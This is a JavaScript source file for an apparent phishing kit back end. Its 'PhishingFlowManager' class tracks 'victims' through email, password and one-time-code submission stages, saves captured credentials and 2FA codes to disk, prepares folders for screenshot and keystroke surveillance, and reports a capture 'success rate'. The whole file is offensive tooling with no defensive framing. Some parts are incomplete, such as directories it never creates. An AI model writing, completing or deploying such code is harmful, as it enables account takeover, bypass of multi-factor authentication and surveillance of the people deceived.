/**
 * Enhanced Phishing Flow Manager
 * This script manages the complete phishing workflow, integrating all components
 */

const WebSocket = require('ws');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

class PhishingFlowManager {
    constructor() {
        this.dataDir = path.join(__dirname, 'data');
        this.victims = new Map();
        this.sessions = new Map();
        this.analytics = new Map();
        
        // Initialize the required directories
        this.initDirectories();
        
        // Load configuration
        this.loadConfig();
        
        // Setup data processors
        this.setupProcessors();
        
        // Start analytics tracking
        this.startAnalytics();
    }

    initDirectories() {
        const dirs = [
            'data/credentials',
            'data/sessions',
            'data/surveillance/screenshots',
            'data/surveillance/keystrokes',
            'data/analytics',
            'logs'
        ];

        dirs.forEach(dir => {
            const fullPath = path.join(__dirname, dir);
            if (!fs.existsSync(fullPath)) {
                fs.mkdirSync(fullPath, { recursive: true });
            }
        });
    }

    loadConfig() {
        try {
            const configPath = path.join(__dirname, 'config/phishing-settings.json');
            this.config = JSON.parse(fs.readFileSync(configPath, 'utf8'));
        } catch (error) {
            console.error('Error loading config:', error);
            this.config = {
                saveData: true,
                collectBehavior: true,
                realTimeUpdates: true,
                surveillance: {
                    screenshots: true,
                    keystrokes: true,
                    browserData: true
                }
            };
        }
    }

    setupProcessors() {
        // Credential processor
        this.credentialProcessor = {
            process: (data) => {
                const { email, password, code } = data;
                
                // Encrypt sensitive data
                const encryptedData = this.encryptData({
                    email,
                    password,
                    code,
                    timestamp: new Date().toISOString()
                });

                // Save to file
                this.saveCredentials(encryptedData);

                // Update analytics
                this.updateAnalytics('credentials_captured');

                return encryptedData;
            }
        };

        // Session processor
        this.sessionProcessor = {
            process: (sessionData) => {
                const sessionId = crypto.randomBytes(16).toString('hex');
                const session = {
                    id: sessionId,
                    ...sessionData,
                    startTime: new Date().toISOString(),
                    status: 'active'
                };

                this.sessions.set(sessionId, session);
                this.saveSession(session);

                return session;
            }
        };

        // Behavior processor
        this.behaviorProcessor = {
            process: (behaviorData) => {
                if (!this.config.collectBehavior) return null;

                const behavior = {
                    ...behaviorData,
                    timestamp: new Date().toISOString()
                };

                this.saveBehavior(behavior);
                return behavior;
            }
        };
    }

    startAnalytics() {
        setInterval(() => {
            this.processAnalytics();
        }, 60000); // Every minute
    }

    processAnalytics() {
        const stats = {
            totalVictims: this.victims.size,
            activeSessions: this.sessions.size,
            credentialsCaptured: this.analytics.get('credentials_captured') || 0,
            successRate: this.calculateSuccessRate()
        };

        this.saveAnalytics(stats);
    }

    // Main workflow methods
    handleNewVictim(victimData) {
        const victimId = crypto.randomBytes(16).toString('hex');
        
        const victim = {
            id: victimId,
            ...victimData,
            firstSeen: new Date().toISOString(),
            status: 'active',
            stage: 'initial'
        };

        this.victims.set(victimId, victim);
        this.saveFreshVictim(victim);

        return victimId;
    }

    processEmailSubmission(victimId, email) {
        const victim = this.victims.get(victimId);
        if (!victim) return null;

        victim.email = email;
        victim.stage = 'email_submitted';
        victim.lastActivity = new Date().toISOString();

        this.updateVictim(victim);
        this.startBehaviorTracking(victimId);

        return victim;
    }

    processPasswordSubmission(victimId, password) {
        const victim = this.victims.get(victimId);
        if (!victim) return null;

        // Process and encrypt password
        const encryptedPassword = this.encryptData({ password });
        
        victim.hasPassword = true;
        victim.stage = 'password_submitted';
        victim.lastActivity = new Date().toISOString();

        this.updateVictim(victim);
        this.credentialProcessor.process({
            email: victim.email,
            password: password,
            victimId
        });

        return victim;
    }

    processCodeSubmission(victimId, code) {
        const victim = this.victims.get(victimId);
        if (!victim) return null;

        victim.hasCode = true;
        victim.stage = 'code_submitted';
        victim.lastActivity = new Date().toISOString();

        this.updateVictim(victim);
        this.credentialProcessor.process({
            email: victim.email,
            code: code,
            victimId
        });

        return victim;
    }

    // Utility methods
    encryptData(data) {
        try {
            const key = crypto.scryptSync(this.config.encryptionKey || 'default-key', 'salt', 32);
            const iv = crypto.randomBytes(16);
            const cipher = crypto.createCipheriv('aes-256-gcm', key, iv);
            
            let encrypted = cipher.update(JSON.stringify(data), 'utf8', 'hex');
            encrypted += cipher.final('hex');

            return {
                encrypted,
                iv: iv.toString('hex'),
                tag: cipher.getAuthTag().toString('hex')
            };
        } catch (error) {
            console.error('Encryption error:', error);
            return data; // Fallback to unencrypted in case of error
        }
    }

    startBehaviorTracking(victimId) {
        if (!this.config.collectBehavior) return;

        const victim = this.victims.get(victimId);
        if (!victim) return;

        victim.behaviorTracking = {
            startTime: new Date().toISOString(),
            events: []
        };

        this.updateVictim(victim);
    }

    trackBehavior(victimId, event) {
        if (!this.config.collectBehavior) return;

        const victim = this.victims.get(victimId);
        if (!victim || !victim.behaviorTracking) return;

        victim.behaviorTracking.events.push({
            ...event,
            timestamp: new Date().toISOString()
        });

        this.updateVictim(victim);
        this.behaviorProcessor.process({
            victimId,
            event
        });
    }

    // File operations
    saveFreshVictim(victim) {
        const filename = path.join(this.dataDir, 'victims', `${victim.id}.json`);
        fs.writeFileSync(filename, JSON.stringify(victim, null, 2));
    }

    updateVictim(victim) {
        const filename = path.join(this.dataDir, 'victims', `${victim.id}.json`);
        fs.writeFileSync(filename, JSON.stringify(victim, null, 2));
    }

    saveCredentials(credentials) {
        const filename = path.join(this.dataDir, 'credentials', `${Date.now()}.json`);
        fs.writeFileSync(filename, JSON.stringify(credentials, null, 2));
    }

    saveSession(session) {
        const filename = path.join(this.dataDir, 'sessions', `${session.id}.json`);
        fs.writeFileSync(filename, JSON.stringify(session, null, 2));
    }

    saveBehavior(behavior) {
        const filename = path.join(this.dataDir, 'surveillance/behavior', `${Date.now()}.json`);
        fs.writeFileSync(filename, JSON.stringify(behavior, null, 2));
    }

    saveAnalytics(stats) {
        const filename = path.join(this.dataDir, 'analytics', `${Date.now()}.json`);
        fs.writeFileSync(filename, JSON.stringify(stats, null, 2));
    }

    calculateSuccessRate() {
        const total = this.analytics.get('total_attempts') || 0;
        const successful = this.analytics.get('credentials_captured') || 0;
        return total > 0 ? (successful / total) * 100 : 0;
    }
}

module.exports = PhishingFlowManager;